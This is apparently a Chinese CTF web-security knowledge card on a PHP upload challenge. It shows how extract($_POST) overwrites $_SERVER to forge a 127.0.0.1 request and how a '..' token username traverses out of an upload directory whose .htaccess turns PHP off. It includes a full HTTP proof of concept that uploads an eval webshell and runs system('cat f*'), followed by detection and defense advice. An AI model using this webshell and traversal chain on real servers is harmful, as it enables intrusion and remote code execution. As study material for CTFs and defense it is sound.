---
id: ctf-web-extract-server-remote-addr-upload-dir-traversal-htaccess-escape
title: PHP 上传题双重绕过：extract($_POST) 用 _SERVER[REMOTE_ADDR] 覆盖超全局伪造 127.0.0.1，token 里目录名 ../ 穿越跳出 php_flag engine off 禁解析目录
type: scenario
domain: ctf
path: ctf/web
technique: extract-server-overwrite-upload-dir-traversal
tags:
- ctf
- web
- php
- extract
- variable-overwrite
- superglobal
- file-upload
- path-traversal
- htaccess
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1110
  verified_at: '2026-12-13T03:25:22+08:00'
  notes: 已对照原文 index.php/upload.php/.htaccess 源码与图片11核对：extract POST 的 _SERVER[REMOTE_ADDR] 覆盖超全局、token username 为 .. 目录穿越、扩展名黑名单仅 jsp/asp/htaccess、php_flag engine off 目录逃逸后 /111.php 执行均一致；验证请求已按原文改为 cat f*；PoC 未复跑
url: /docs/ctf/web/ctf-web-extract-server-remote-addr-upload-dir-traversal-htaccess-escape/
draft: false
kb_aliases:
- extract 覆盖 REMOTE_ADDR
- $_SERVER 变量覆盖
- token 目录名穿越
- php_flag engine off 绕过
- 上传目录穿越
- 伪造本地 IP
---

## 一句话结论

上传页把 `extract($_POST)` 放在 `$_SERVER['REMOTE_ADDR'] == "127.0.0.1"` 判断之前，提交 `_SERVER[REMOTE_ADDR]=127.0.0.1` 会用一个只含该键的数组整体替换 `$_SERVER` 超全局，从而伪造本地请求看到上传表单；上传目录由 Cookie 中 base64 JSON token 的 `username` 拼接且未过滤，把 username 设为 `..` 并配合 `111.php` 文件名即可穿越到上传目录之外，绕过该目录自动写入的 `.htaccess`（`php_flag engine off`）落马。

## 原理

- **extract 覆盖超全局**：PHP 的 `extract($_POST)` 默认 `EXTR_OVERWRITE`，会把 POST 中的键注册为同名变量；POST 名 `_SERVER[REMOTE_ADDR]` 被解析成数组 `$_POST['_SERVER']`，extract 后局部作用域里的 `$_SERVER` 变成攻击者数组，后续 `$_SERVER['REMOTE_ADDR']` 读到的就是提交值。这比伪造 X-Forwarded-For 更进一步：不需要应用信任代理头，而是直接替换超全局。
- **token 目录名未校验**：上传路径为 `upload/` + token 中 `username` + `/` + 原始文件名；`username` 可为 `..`，`file_path` 变成 `upload/../111.php`，落到上传目录的父目录（站点根或其它目录）。
- **.htaccess 禁解析被绕开**：代码会在每个上传子目录写 `.htaccess`（`php_flag engine off`），只对所在目录及子目录生效；把文件写到该目录之外后，这条规则不再约束目标文件。扩展名黑名单只列 `jsp`/`asp`/`htaccess`，`.php` 可上传。
- **为什么成立**：IP 校验与文件落地位置都依赖可被覆盖/未校验的变量，两处防御分别被变量覆盖与目录穿越击破；目标目录最终能否执行 PHP 取决于其 Apache 配置（无 engine off、无 AddType text/plain 等）。

## 触发条件

- PHP 应用，上传相关逻辑先 `extract($_POST)`（或类似变量覆盖）再做 IP/角色判断。
- 上传目录由用户可控字段（token/表单）拼接，未过滤 `../`。
- 上传目录被 `.htaccess` 或目录配置禁止 PHP 解析，但存在可写且允许执行 PHP 的父目录/兄弟目录。
- 扩展名黑名单未拦截 PHP（仅拦 jsp/asp/htaccess 之类）。

## 利用步骤

1. 登录或直接构造 Cookie：`token = base64({"username":"..","password":"x","filename":"111.php"})`。
2. POST 到首页/上传页，带上 `_SERVER[REMOTE_ADDR]=127.0.0.1`，绕过本地 IP 限制拿到上传表单或上传逻辑。
3. 上传 `111.php`，内容为 `<?php eval($_POST[1]);?>` 或冰蝎等马。
4. 文件落到 `upload/../111.php`；访问站点根下的 `/111.php`，用 `1=system('cat f*')` 验证执行。
5. 若目标目录不能执行 PHP，换其它可写目录（如 `../../` 到其它站点目录、或模板/静态目录）。

## PoC

```http
Cookie: token=eyJ1c2VybmFtZSI6Ii4uIiwicGFzc3dvcmQiOiJ4IiwiZmlsZW5hbWUiOiIxMTEucGhwIn0=
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="_SERVER[REMOTE_ADDR]"

127.0.0.1
------x
Content-Disposition: form-data; name="file"; filename="111.php"
Content-Type: image/jpeg

<?php eval($_POST[1]);?>
------x--
```

## 变体与关联

- 关联：[[web-generic-auth-beescms-extract-post-session-overwrite]]（extract 覆盖会话变量）、[[web-generic-file-upload-editor-image-dir-param-traversal-upload]]（上传目录参数穿越）；本卡组合点为「覆盖超全局绕过 IP 校验 + token 目录名穿越跳出禁解析目录」。
- 变体：`extract($_GET)`/`parse_str` 同理会覆盖 `$_SERVER`、`$_SESSION` 等；目录穿越也可用双写 `....//`、URL 编码绕过简单过滤。

## 检测与防御

- 检测：请求参数出现 `_SERVER`、`_SESSION` 等超全局名；上传请求文件名/目录含 `../`；落盘路径解析后越出上传根目录。
- 防御：禁用 `extract` 处理用户输入；IP/角色判断用不可覆盖的服务端值；上传目录用固定 ID 生成、不拼接用户字段；对最终路径做 `realpath` 前缀校验；上传目录禁止脚本执行且不依赖可被穿越的 .htaccess。
